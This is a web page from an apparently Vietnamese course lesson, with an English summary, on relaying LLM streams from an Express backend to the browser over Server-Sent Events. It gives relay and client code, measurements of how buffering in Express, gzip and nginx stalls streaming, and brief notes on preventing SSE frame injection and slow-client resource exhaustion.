<p><strong>Done when:</strong> Case B in <code>02-do-buffer-va-gzip-va-proxy.mjs</code> flips from <code>BUFFERED_DUMP</code> (0% spread) to <code>REAL_STREAMING</code> (&gt;40% spread) after flushing (or skipping gzip), your new 6th case in <code>03-dong-ket-noi-va-loi-giua-luong.mjs</code> returns <code>HTTP 502</code> JSON with <code>activeStreams=0</code> and <code>activeHeartbeats=0</code>, and <code>04-phong-thu-sse-injection-va-slow-client.mjs</code> cuts <code>slow_attacker</code> ~120 ms faster (lower <code>duration</code>, ~21/120 chunks) with <code>upstreamAborted=true</code> and <code>huy: true</code> in <code>llm.nhatKy</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">SSE Relay (Backend Proxy)</span><span class="v">An Express/FastAPI endpoint sitting between the browser and the LLM provider to hide API keys, enforce auth/quotas, and normalize stream events.</span></div>
<div class="kv"><span class="k">Normalized Event Contract</span><span class="v">Your app's own stable SSE event schema (<code>meta</code>, <code>delta</code>, <code>done</code>, <code>error</code>) decoupled from OpenAI or Anthropic wire differences.</span></div>
<div class="kv"><span class="k">Buffering (proxy_buffering / gzip)</span><span class="v">Intermediate holding of small response chunks in memory before forwarding, which ruins live LLM streaming by dumping all text at once.</span></div>
<div class="kv"><span class="k">X-Accel-Buffering: no</span><span class="v">An HTTP response header telling nginx to disable response buffering for that specific streaming request.</span></div>
<div class="kv"><span class="k">res.flushHeaders()</span><span class="v">Node.js HTTP method that immediately transmits the status line and headers onto the TCP socket before the first body chunk arrives.</span></div>
<div class="kv"><span class="k">Heartbeat (: ping)</span><span class="v">Periodic SSE comment line ignored by parsers that keeps idle connections alive across nginx and Cloudflare during long prefill/thinking pauses.</span></div>
<div class="kv"><span class="k">Backpressure (drain)</span><span class="v">Signal from <code>res.write() === false</code> indicating the client's send buffer is full; pausing until <code>'drain'</code> (with a timeout) prevents server RAM exhaustion.</span></div>
<div class="kv"><span class="k">SSE Frame Injection</span><span class="v">Vulnerability where unescaped newlines in raw <code>data:</code> text break frame boundaries and forge fake SSE events; prevented by <code>JSON.stringify()</code>.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Never call LLM APIs directly from browser JavaScript — relay every stream through your backend using <code>POST</code> + <code>fetch</code> + <code>ReadableStream</code> instead of <code>GET</code> <code>EventSource</code>, and normalize OpenAI/Anthropic chunks into one unified app SSE contract (<code>meta</code>, <code>delta</code>, <code>done</code>, <code>error</code>).</li>
<li>Live streaming dies if even <em>one</em> of four layers buffers: Express accumulation, gzip/brotli middleware, nginx <code>proxy_buffering</code>, or CDN transformation — skip compression on <code>text/event-stream</code>, send <code>Cache-Control: no-cache, no-transform</code> + <code>X-Accel-Buffering: no</code>, call <code>res.flushHeaders()</code>, and set <code>proxy_buffering off; gzip off;</code> on nginx.</li>
<li>Validate input, auth, and quotas <em>before</em> committing <code>HTTP 200</code> SSE headers; once <code>res.headersSent</code> is true, never call <code>res.status(500)</code> — emit a sanitized <code>event: error</code> instead.</li>
<li>Always detect silent mid-stream upstream drops via an explicit <code>sawTerminal</code> flag, send periodic <code>: ping</code> heartbeats during long pauses, and clean up timers + call <code>res.end()</code> + release concurrency slots inside <code>finally</code>.</li>
<li>Always encode SSE payloads with <code>JSON.stringify()</code> to prevent newline/frame injection, and enforce backpressure (<code>res.write() === false</code> → wait for <code>'drain'</code> with a timeout) so slow-read clients cannot exhaust VPS RAM or waste upstream tokens.</li>
<li>Next up in <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Lesson 3.4</a>: cancelling a stream mid-flight from the user's Stop button or closed browser tab all the way to the LLM API.</li>
</ul>

<a class="link-card" href="https://html.spec.whatwg.org/multipage/server-sent-events.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">WHATWG HTML Standard — Server-Sent Events</span><span class="lc-sub">Official wire specification for text/event-stream framing, comment heartbeats, newline parsing rules, and reconnection behavior.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Server-sent events</span><span class="lc-sub">Practical browser reference covering SSE event streams, EventSource limitations, and HTTP/2 connection multiplexing notes.</span></span>
</a>
<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OpenAI API Reference — Chat Completions (Streaming)</span><span class="lc-sub">Official specification for stream: true, stream_options.include_usage, delta chunks, and finish_reason handling.</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📙</span>
  <span class="lc-body"><span class="lc-title">Anthropic Docs — Messages API &amp; Streaming</span><span class="lc-sub">Official reference for Claude streaming event lifecycle (message_start, content_block_delta, message_delta, message_stop, ping).</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Security guidance including LLM05 (Improper Output Handling) and LLM10 (Unbounded Consumption) relevant to public streaming endpoints.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.3 · Phản hồi dạng streaming</span>
<h2>Chuyển tiếp stream từ LLM ra trình duyệt qua SSE: không buffer, đóng kết nối sạch và không sập giữa chừng</h2>
<p class="lead">Ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Bài 3.2</a>, đoạn script Node.js của bạn đã đọc ngon lành từng mẩu chữ (chunk) từ OpenAI và Anthropic trong cửa sổ dòng lệnh. Nhưng người dùng thật không ngồi trước terminal — họ ngồi trước trình duyệt web, cách backend của bạn qua Cloudflare và nginx. Bài này dạy bạn dựng tầng trung gian Express chuyển tiếp (forward) stream qua SSE mà giữ kín API key, gộp nhiều nhà cung cấp về một hợp đồng sự kiện duy nhất, gỡ sạch 4 cổ chai gom hàng (buffer) để chữ chảy thật từng từ, đóng kết nối đúng lúc kể cả khi nhà cung cấp rớt giữa câu, và phòng thủ tấn công tiêm khung SSE lẫn client đọc chậm.</p>

<h3>1. Kiến trúc chuyển tiếp (Relay): vì sao trình duyệt KHÔNG bao giờ gọi thẳng LLM, và vì sao chat AI dùng POST + fetch thay vì EventSource</h3>
<p>Hãy tưởng tượng một quán ăn đông khách. Nhà cung cấp LLM (LLM provider) là <strong>căn bếp</strong> (nguyên liệu đắt tiền, bếp lửa nóng), backend Express của bạn là <strong>người phục vụ bưng từng món nóng ra bàn ngay khi vừa làm xong</strong>, còn trình duyệt web là <strong>khách ngồi tại bàn</strong>. Nếu bạn cho khách tự đi thẳng vào bếp — tức gọi API LLM trực tiếp từ JavaScript trên trình duyệt — bốn rắc rối ập tới ngay lập tức: khoá API (API key) lộ trắng trong DevTools để bất kỳ ai lấy đi đốt tiền của bạn, bạn không kiểm soát được người dùng đã đăng nhập hay chạm trần token/ngày chưa, dính chính sách CORS (Cross-Origin Resource Sharing — chia sẻ tài nguyên khác nguồn) của trình duyệt, và backend chẳng bao giờ thấy nội dung hội thoại để lưu vào PostgreSQL.</p>
<p>Vì vậy, mọi tính năng AI trong sản phẩm thật đều đặt một <strong>tầng chuyển tiếp (relay / backend proxy)</strong> ở giữa: trình duyệt gửi câu hỏi tới endpoint Express của bạn, Express lấy khoá bí mật từ <code>process.env</code>, gọi nhà cung cấp LLM với <code>stream: true</code>, rồi đẩy ngược từng mẩu chữ về trình duyệt qua <strong>Server-Sent Events (SSE — sự kiện đẩy một chiều từ máy chủ)</strong> ngay khoảnh khắc nhận được.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/api-design/learn?lessonSlug=api-10-3-realtime">API &amp; System Design — Bài 10.4 (API thời gian thực: polling, SSE hay WebSocket — chọn hợp đồng)</a>: SSE là một response HTTP giữ mở có kiểu <code>text/event-stream</code> đẩy sự kiện một chiều từ server xuống client bằng các dòng <code>event:</code>/<code>data:</code> kết thúc bởi một dòng trống, giữ kết nối qua proxy bằng dòng chú thích <code>: ping</code>, và cần tránh nén/giữ đệm ở proxy. Bạn cũng có thể xem lại nền tảng tầng mạng ở <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-9-1-polling-sse">Networking for Developers — Bài 9.1</a>. Bài này không lặp lại phần chọn giữa polling/WebSocket hay phát sóng bảng điều khiển, mà đi sâu vào <strong>chuyển tiếp luồng token hữu hạn của LLM</strong> từ Express ra trình duyệt.</p></div>

<p>Cú bất ngờ đầu tiên mà hầu như sinh viên nào chuyển từ SSE thông báo sang SSE chat AI cũng vấp phải: <strong>với chat LLM, ĐỪNG mặc định dùng <code>new EventSource(url)</code> có sẵn của trình duyệt</strong>. Hãy đặt hai cách cạnh nhau để thấy lý do rất thực tế:</p>

<table>
<thead>
<tr>
<th>Tiêu chí</th>
<th><code>new EventSource(url)</code> (GET)</th>
<th><code>fetch(url, { method: 'POST' })</code> + <code>ReadableStream</code></th>
</tr>
</thead>
<tbody>
<tr>
<td><strong>Phương thức HTTP &amp; dữ liệu gửi đi</strong></td>
<td>Chỉ gửi được <code>GET</code> — bắt buộc nhét cả prompt lên chuỗi truy vấn URL (đụng giới hạn độ dài URL và làm lộ câu hỏi nhạy cảm của người dùng vào access log của nginx/proxy)</td>
<td>Gửi <code>POST</code> kèm body JSON — truyền thoải mái prompt dài, mảng lịch sử hội thoại và tuỳ chọn model</td>
</tr>
<tr>
<td><strong>Header xác thực</strong></td>
<td>Chỉ gửi được cookie (qua <code>{ withCredentials: true }</code>), không tự gắn được header tuỳ chỉnh như <code>Authorization: Bearer …</code> hay CSRF token</td>
<td>Gắn được header tuỳ chỉnh như <code>Authorization</code>, CSRF token, đồng thời kiểm soát gửi cookie qua tuỳ chọn <code>credentials</code></td>
</tr>
<tr>
<td><strong>Khi câu trả lời LLM kết thúc</strong></td>
<td>Mặc định coi việc luồng đóng là "rớt mạng" và <strong>tự động nối lại</strong> nếu client quên gọi <code>es.close()</code> ở sự kiện kết thúc — rất dễ gọi lại prompt và tốn tiền hai lần!</td>
<td>Đọc tới <code>done: true</code> rồi dừng êm; tuyệt đối không tự gọi lại lời gọi LLM mất tiền</td>
</tr>
<tr>
<td><strong>Xử lý lỗi HTTP 400 / 401 / 429</strong></td>
<td>Chỉ bắn sự kiện <code>onerror</code> chung chung, không đọc được body JSON báo lỗi hay header <code>Retry-After</code></td>
<td>Đọc bình thường <code>resp.status</code>, <code>resp.headers</code> và <code>await resp.json()</code> trước khi vào vòng đọc stream</td>
</tr>
</tbody>
</table>

<p>Quyết định thiết kế quan trọng thứ hai là <strong>chuẩn hoá hợp đồng sự kiện SSE (normalized event contract) ngay tại backend</strong>. Nhớ lại ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Bài 3.2</a>: OpenAI trả <code>choices[0].delta.content</code> và chốt bằng <code>[DONE]</code>, còn Anthropic trả chuỗi <code>message_start</code>, <code>content_block_delta</code> (<code>text_delta</code>) rồi <code>message_stop</code>. Đừng bao giờ nối thẳng luồng byte thô của nhà cung cấp ra trình duyệt! Hãy dịch mọi nhà cung cấp về <strong>một giao thức ứng dụng nhỏ, ổn định do chính bạn định nghĩa</strong>:</p>
<ul>
<li><code>event: meta</code> — gửi một lần khi luồng bắt đầu (<code>requestId</code>, tên vai trò model).</li>
<li><code>event: delta</code> — gửi ngay cho từng mẩu chữ tăng thêm (<code>{"text":"…"}</code>).</li>
<li><code>event: done</code> — gửi một lần khi hoàn tất sạch, kèm <code>finishReason</code> và <code>usage</code> (số token vào/ra) đã chuẩn hoá.</li>
<li><code>event: error</code> — gửi khi có sự cố xảy ra <em>sau lúc</em> đã lỡ gửi header HTTP <code>200</code> (chỉ mã lỗi an toàn + câu thông báo dễ hiểu, tuyệt đối không lộ stack trace hay thông tin nội bộ).</li>
</ul>

<div class="note-ct"><p><strong>Chuyện vận hành thật từ cuongthai.com:</strong> Mọi lời gọi AI trên cuongthai.com đều đi qua một lớp cổng (gateway) có chuỗi dự phòng tự động (cổng 1 hỏng ⇒ tự chuyển cổng 2 ⇒ cổng 3 ngay trong cùng lượt) và bảng "việc → model" đổi qua biến môi trường. Nhờ backend chuẩn hoá luồng stream về một hợp đồng SSE thống nhất, khi đổi model cho một tính năng hoặc nhảy sang cổng dự phòng, <strong>frontend không phải sửa một dòng code nào</strong>.</p></div>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Trình duyệt gửi POST JSON</span><span class="lz-d"><code>fetch('/api/chat/stream', { method: 'POST' })</code> kèm thông tin đăng nhập và tin nhắn; tuyệt đối không có khoá API LLM ở frontend.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Biên mạng &amp; Reverse Proxy</span><span class="lz-d">Cloudflare và nginx chuyển request vào Express với chế độ tắt đệm (buffering) và tắt nén gzip cho tuyến SSE.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Express kiểm tra &amp; mở luồng LLM</span><span class="lz-d">Kiểm tra đăng nhập, hợp lệ dữ liệu, hạn mức; gọi OpenAI hoặc Anthropic với <code>stream: true</code> bằng khoá bí mật trên server.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Chuẩn hoá &amp; đẩy đi ngay lập tức</span><span class="lz-d">Dịch chunk riêng của từng hãng thành khung JSON thống nhất <code>meta</code> / <code>delta</code> / <code>done</code> và ghi thẳng ra socket không tích trữ.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Trình duyệt đọc ReadableStream</span><span class="lz-d">Giải mã UTF-8 bằng <code>TextDecoder({ stream: true })</code>, tách khung SSE, hiện chữ dần lên màn hình và đóng sạch khi gặp <code>done</code>.</span></div>
</div>

<h4>Chạy thử từng bước 1: Express 5 chuẩn hoá stream từ cả OpenAI lẫn Anthropic về một hợp đồng SSE duy nhất</h4>
<p><em>Lưu ý cho toàn bộ demo trong bài:</em> Output dưới đây chạy với máy chủ LLM giả cục bộ (<code>cong-cu/llm-gia.mjs</code>) trên máy soạn (macOS arm64, Node v26.8.1 — một lần chạy; thời gian trên máy bạn sẽ khác). Câu chữ model thật sẽ khác, nhưng định dạng request/response/stream, cách gọi hai SDK chính thức (<code>openai</code> v5.23.2 và <code>@anthropic-ai/sdk</code> v1.15.0) và bộ header Express 5 SSE là thật — trên máy bạn chỉ cần đổi <code>baseURL</code> và gắn khoá thật qua biến môi trường là chạy.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/01-relay-sse-express-chuan-hoa.mjs (Express 5 relay chuẩn hoá cả OpenAI lẫn Anthropic)</span>
const ANTHROPIC_FINISH_MAP = {
  end_turn: 'stop',
  max_tokens: 'length',
  tool_use: 'tool_calls',
};

function sendSse(res, eventName, payload) {
  if (res.writableEnded || res.destroyed) return false;
  return res.write(&#96;event: &#36;{eventName}&#92;ndata: &#36;{JSON.stringify(payload)}&#92;n&#92;n&#96;);
}

app.post('/api/chat/stream', async (req, res) =&gt; {
  const { provider = 'openai', message } = req.body ?? {};
  const userId = req.get('x-user-id');

  <span class="tok-comment">// Kiểm tra xác thực và input TRƯỚC khi gửi header HTTP 200 SSE</span>
  if (!userId) return res.status(401).json({ code: 'UNAUTHORIZED', message: 'Thiếu xác thực người dùng' });
  if (typeof message !== 'string' || !message.trim()) {
    return res.status(400).json({ code: 'INVALID_INPUT', message: 'Tin nhắn không được rỗng' });
  }
  if (provider !== 'openai' &amp;&amp; provider !== 'anthropic') {
    return res.status(400).json({ code: 'UNSUPPORTED_PROVIDER', message: 'Provider không hợp lệ' });
  }

  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('Connection', 'keep-alive');
  res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  const requestId = &#96;req_&#36;{provider}_&#36;{Date.now().toString(36)}&#96;;
  sendSse(res, 'meta', { requestId, provider, model: provider === 'openai' ? 'MODEL_CHAT_OA' : 'MODEL_CHAT_AN' });

  let finishReason = null;
  let usage = null;
  let deltaCount = 0;

  try {
    if (provider === 'openai') {
      const stream = await openai.chat.completions.create({
        model: 'MODEL_CHAT_OA',
        stream: true,
        stream_options: { include_usage: true },
        messages: [
          { role: 'system', content: 'Bạn là trợ lý đặt phòng LabFlow.' },
          { role: 'user', content: message },
        ],
      });
      for await (const chunk of stream) {
        const text = chunk.choices?.[0]?.delta?.content;
        if (text) {
          deltaCount++;
          sendSse(res, 'delta', { text });
        }
        if (chunk.choices?.[0]?.finish_reason) finishReason = chunk.choices[0].finish_reason;
        if (chunk.usage) {
          usage = { inputTokens: chunk.usage.prompt_tokens, outputTokens: chunk.usage.completion_tokens };
        }
      }
    } else {
      const stream = await anthropic.messages.create({
        model: 'MODEL_CHAT_AN',
        max_tokens: 256,
        stream: true,
        system: 'Bạn là trợ lý đặt phòng LabFlow.',
        messages: [{ role: 'user', content: message }],
      });
      let inputTokens = 0;
      let outputTokens = 0;
      for await (const ev of stream) {
        if (ev.type === 'message_start') inputTokens = ev.message?.usage?.input_tokens ?? 0;
        if (ev.type === 'content_block_delta' &amp;&amp; ev.delta?.type === 'text_delta') {
          deltaCount++;
          sendSse(res, 'delta', { text: ev.delta.text });
        }
        if (ev.type === 'message_delta') {
          const sr = ev.delta?.stop_reason;
          finishReason = sr ? (ANTHROPIC_FINISH_MAP[sr] ?? sr) : finishReason;
          outputTokens = ev.usage?.output_tokens ?? outputTokens;
        }
      }
      usage = { inputTokens, outputTokens };
    }

    sendSse(res, 'done', { requestId, finishReason, deltaCount, usage });
  } catch (err) {
    sendSse(res, 'error', { code: 'UPSTREAM_ERROR', message: 'Không thể hoàn tất phản hồi AI' });
  } finally {
    if (!res.writableEnded) res.end();
  }
});</code></pre>

<p>Ở phía trình duyệt, client chỉ cần đúng một hàm <code>consumeWebSse()</code> thống nhất: để ý bước <code>if (!resp.ok)</code> đọc body lỗi JSON (<code>400</code>/<code>401</code>/<code>429</code>) và header <code>Retry-After</code> <em>trước khi</em> đụng tới <code>resp.body.getReader()</code>, sau đó mới giải mã UTF-8 dạng luồng và tách từng khung SSE theo dòng trống (<code>&#92;n&#92;n</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/01-relay-sse-express-chuan-hoa.mjs (hàm client web đọc SSE)</span>
async function consumeWebSse(provider) {
  const t0 = performance.now();
  const resp = await fetch(&#96;http://127.0.0.1:&#36;{APP_PORT}/api/chat/stream&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'x-user-id': 'SE180101' },
    body: JSON.stringify({ provider, message: 'Phòng B201 sáng mai trống không?' }),
  });

  <span class="tok-comment">// Đọc lỗi 400/401/429 dạng JSON + Retry-After TRƯỚC khi mở ReadableStream</span>
  if (!resp.ok) {
    const errBody = await resp.json().catch(() =&gt; ({}));
    const retryAfter = resp.headers.get('retry-after');
    throw new Error(&#96;HTTP &#36;{resp.status} &#36;{errBody.code ?? 'ERROR'}&#36;{retryAfter ? &#96; (Retry-After: &#36;{retryAfter}s)&#96; : ''}: &#36;{errBody.message ?? ''}&#96;);
  }

  const reader = resp.body.getReader();
  const decoder = new TextDecoder('utf-8');
  let buf = '', firstDeltaMs = null, fullText = '', leakedKey = false, donePayload = null;
  const eventCounts = {};

  while (true) {
    const { value, done } = await reader.read();
    if (done) break;
    const decoded = decoder.decode(value, { stream: true });
    if (decoded.includes(SECRET_API_KEY)) leakedKey = true;
    buf += decoded.replace(/&#92;r&#92;n/g, '&#92;n');

    let sep;
    while ((sep = buf.indexOf('&#92;n&#92;n')) !== -1) {
      const frame = buf.slice(0, sep);
      buf = buf.slice(sep + 2);
      let eventName = 'message';
      const dataLines = [];
      for (const line of frame.split('&#92;n')) {
        if (!line || line.startsWith(':')) continue;
        if (line.startsWith('event:')) eventName = line.slice(6).trim();
        else if (line.startsWith('data:')) dataLines.push(line.slice(5).trimStart());
      }
      if (!dataLines.length) continue;
      const payload = JSON.parse(dataLines.join('&#92;n'));
      eventCounts[eventName] = (eventCounts[eventName] ?? 0) + 1;
      if (eventName === 'delta') {
        if (firstDeltaMs === null) firstDeltaMs = Math.round(performance.now() - t0);
        fullText += payload.text;
      } else if (eventName === 'done') {
        donePayload = payload;
      }
    }
  }
  return { firstDeltaMs, totalMs: Math.round(performance.now() - t0), eventCounts, donePayload, fullText, leakedKey };
}</code></pre>

<pre><code class="language-bash">node chay/llm-3-3-sse-web/01-relay-sse-express-chuan-hoa.mjs</code></pre>
<div class="out">=== PROVIDER: OPENAI ===
HTTP 200 | content-type=text/event-stream; charset=utf-8
cache-control=no-cache, no-transform | x-accel-buffering=no
Events={"meta":1,"delta":16,"done":1} | FirstDelta=67ms | Total=498ms
Done: finishReason=stop | usage={"inputTokens":25,"outputTokens":19} | apiKeyLeaked=false
Text: Phòng B201 còn trống từ 09:00 đến 11:00 sáng mai. Bạn có muốn giữ chỗ không?
=== PROVIDER: ANTHROPIC ===
HTTP 200 | content-type=text/event-stream; charset=utf-8
cache-control=no-cache, no-transform | x-accel-buffering=no
Events={"meta":1,"delta":16,"done":1} | FirstDelta=48ms | Total=477ms
Done: finishReason=stop | usage={"inputTokens":16,"outputTokens":19} | apiKeyLeaked=false
Text: Phòng B201 còn trống từ 09:00 đến 11:00 sáng mai. Bạn có muốn giữ chỗ không?</div>

<p>Đọc hai khối output cạnh nhau: dù ở phía sau OpenAI và Anthropic dùng hai giao thức hoàn toàn khác nhau, client web chỉ chạy <em>đúng một</em> hàm <code>consumeWebSse()</code> và nhận về y hệt <code>Events={"meta":1,"delta":16,"done":1}</code>, <code>finishReason=stop</code> đã chuẩn hoá (bảng <code>ANTHROPIC_FINISH_MAP</code> ánh xạ đủ cả <code>max_tokens → length</code> và <code>tool_use → tool_calls</code>), mẩu chữ đầu tiên hiện sau <code>48–67 ms</code> thay vì chờ gần <code>500 ms</code>, và <code>apiKeyLeaked=false</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Đẩy thẳng byte SSE thô của OpenAI/Anthropic ra trình duyệt hoặc dùng <code>EventSource</code> cho chat AI mất tiền.</strong> Nếu đẩy nguyên xi luồng thô của nhà cung cấp ra React, code frontend bị trói chết vào cấu trúc JSON của một hãng (<code>choices[0].delta</code> khác hẳn <code>content_block_delta</code>) và bất kỳ thông báo lỗi upstream nào cũng có nguy cơ làm lộ URL cổng nội bộ hay mã model. Tệ hơn, nếu mở chat LLM qua <code>GET</code> + <code>new EventSource()</code> mà quên gọi <code>close()</code> khi hết câu, trình duyệt sẽ tự động nối lại sau vài giây và bắn lại đúng câu hỏi đó thành vòng lặp đốt tiền.</p></div>

<h3>2. Không buffer toàn bộ trước khi gửi: bốn "cổ chai gom hàng" biến streaming thành màn hình đứng yên</h3>
<p>Hình dung một băng chuyền chuyển bánh nóng từ lò nướng ra quầy bán. Chỉ cần <em>một</em> trạm trung gian trên băng chuyền có thói quen gom đủ 20 cái bánh thành một thùng rồi mới chuyền tiếp, khách đứng trước quầy sẽ nhìn khoảng không suốt 8 giây rồi bị đổ ập 20 cái bánh vào tay trong cùng một mili-giây. Trong lập trình web, hành động giữ dữ liệu tạm trong bộ nhớ chờ đủ lượng mới xả ra đó gọi là <strong>buffering (giữ đệm)</strong>.</p>
<p>Đây là lỗi kinh điển nhất khi sinh viên hay lập trình viên mới deploy tính năng AI lên mạng: <em>"Chạy trên <code>localhost:3000</code> chữ chạy từng từ mượt như lụa, sao đẩy lên VPS thì đứng hình 8 giây rồi cả đoạn văn hiện bụp ra một cục?"</em> Trên một hạ tầng thật giống <strong>cuongthai.com</strong> (<code>Cloudflare → nginx → Docker Compose (Express + Next.js)</code> trên một VPS 6 GB RAM), có tới <strong>bốn điểm riêng biệt</strong> có thể âm thầm gom hàng giết chết streaming:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng 1 · Code Express</span><span class="lz-v">Tự gom hết mẩu chữ trong vòng <code>for await</code> rồi mới ghi ra <code>res</code>, hoặc quên gọi <code>res.flushHeaders()</code>. Cách chữa: có delta nào ghi <code>res.write()</code> ngay mẩu đó và đẩy header ngay lập tức.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 2 · Middleware nén Gzip / Brotli</span><span class="lz-v">Middleware <code>compression()</code> gắn toàn cục giữ các mẩu SSE nhỏ 20–40 byte trong bộ đệm nén (vài KB) để tối ưu tỉ lệ nén. Cách chữa: bỏ qua nén với <code>text/event-stream</code> và gửi <code>Cache-Control: no-cache, no-transform</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 3 · Reverse Proxy (nginx)</span><span class="lz-v">nginx mặc định bật <code>proxy_buffering on</code>, gom phản hồi vào bộ đệm trước khi trả khách. Cách chữa: Express gửi <code>X-Accel-Buffering: no</code> VÀ cấu hình <code>proxy_buffering off; gzip off;</code> ở khối <code>location</code> dành cho AI stream.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 4 · CDN &amp; Áp suất ngược (Backpressure)</span><span class="lz-v">CDN có thể tự nén lại hoặc giữ đệm nếu thiếu <code>no-transform</code> (và Cloudflare cắt request treo quá ~100–125 giây bằng mã 524). Ở chiều ngược lại, nếu điện thoại 3G của người dùng đọc quá chậm mà Express cứ gọi <code>res.write()</code> mù quáng, Node.js sẽ dồn hàng MB vào RAM VPS trừ khi bạn tôn trọng giá trị trả về <code>res.write() === false</code> (backpressure).</span></div>
</div>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/nginx/learn?lessonSlug=nginx-3-3-dem-va-luong-chay">Nginx — Bài 3.3 (Đệm, và cái gì THỰC SỰ làm hỏng luồng chảy)</a>: cơ chế <code>proxy_buffering</code> và <code>proxy_buffer_size</code> bên trong nginx. Về cơ chế áp suất ngược (backpressure) của stream Node.js trên tệp lớn, xem lại <a href="/courses/nodejs/learn?lessonSlug=nodejs-3-3-stream">Node.js — Bài 3.3</a>. Ngay dưới đây chúng ta đo thật cả bốn tầng trên cùng một luồng token LLM.</p></div>

<h4>Chạy thử từng bước 2: Đo thật 5 kịch bản để tận mắt thấy buffer phá hỏng streaming thế nào</h4>
<p>Tệp <code>02-do-buffer-va-gzip-va-proxy.mjs</code> cho cùng một luồng LLM giả gồm 19 từ (trễ mẩu đầu 40 ms + 35 ms mỗi từ) đi qua 5 đường thật: (A) Express gom hết vào mảng rồi mới ghi, (B) Express đẩy SSE qua <code>zlib.createGzip()</code> mà không flush, (C) một reverse proxy mô phỏng <code>proxy_buffering on</code> của nginx (ngưỡng đệm 16 KB) khi Express quên gửi <code>X-Accel-Buffering: no</code>, (D) chính proxy đó khi Express gửi đúng <code>X-Accel-Buffering: no</code>, và (E) Express chuẩn chạy trực tiếp.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/02-do-buffer-va-gzip-va-proxy.mjs (route chuẩn vs kiểm tra proxy)</span>
app.post('/good/stream', async (req, res) =&gt; {
  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('Connection', 'keep-alive');
  if (req.query.accel !== 'omit') res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  const stream = await openLlmStream();
  for await (const c of stream) {
    const text = c.choices?.[0]?.delta?.content;
    if (text) res.write(&#96;event: delta&#92;ndata: &#36;{JSON.stringify({ text })}&#92;n&#92;n&#96;);
  }
  res.write(&#96;event: done&#92;ndata: &#36;{JSON.stringify({ finishReason: 'stop' })}&#92;n&#92;n&#96;);
  res.end();
});</code></pre>

<pre><code class="language-bash">node chay/llm-3-3-sse-web/02-do-buffer-va-gzip-va-proxy.mjs</code></pre>
<div class="out">Kich ban (19 tu tu LLM gia, treDau=40ms, treMoiTu=35ms):
A. Express gom het roi moi gui       | first= 752ms | last= 752ms | spread=   0ms ( 0%) | deltas=19 | BUFFERED_DUMP
B. Express gzip khong flush          | first= 747ms | last= 747ms | spread=   0ms ( 0%) | deltas=19 | BUFFERED_DUMP
C. Proxy buffer ON (thieu header)    | first= 757ms | last= 757ms | spread=   0ms ( 0%) | deltas=19 | BUFFERED_DUMP
D. Proxy + X-Accel-Buffering: no     | first=  46ms | last= 700ms | spread= 654ms (89%) | deltas=19 | REAL_STREAMING
E. Express chuan (truc tiep)         | first=  44ms | last= 689ms | spread= 645ms (89%) | deltas=19 | REAL_STREAMING</div>

<p>Nhìn thật kỹ bảng số đo trên (một lần chạy trên máy soạn macOS arm64, Node v26.8.1). Ở cả ba kịch bản A, B và C, client vẫn nhận đủ 19 khung <code>event: delta</code> — nên một bài test ngây thơ chỉ kiểm <code>deltas === 19</code> sẽ báo xanh giả! Nhưng thực tế <strong>mẩu chữ đầu tiên phải đợi tận 747–757 ms và độ trải (spread) là 0 ms (0%)</strong>: cả 19 mẩu chữ đổ ập xuống trình duyệt trong cùng một mili-giây, giết chết hoàn toàn trải nghiệm streaming (hệt hiện tượng "stream giả" từng đo gặp trên cổng AI của cuongthai.com ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Bài 3.1</a>). Ngay khi tắt nén trên SSE và gửi <code>X-Accel-Buffering: no</code> (kịch bản D), chữ đầu tiên xuất hiện sau <strong>46 ms</strong> (gần sát chạy trực tiếp <strong>44 ms</strong>) với độ trải đều <strong>89%</strong> suốt thời gian trả lời.</p>

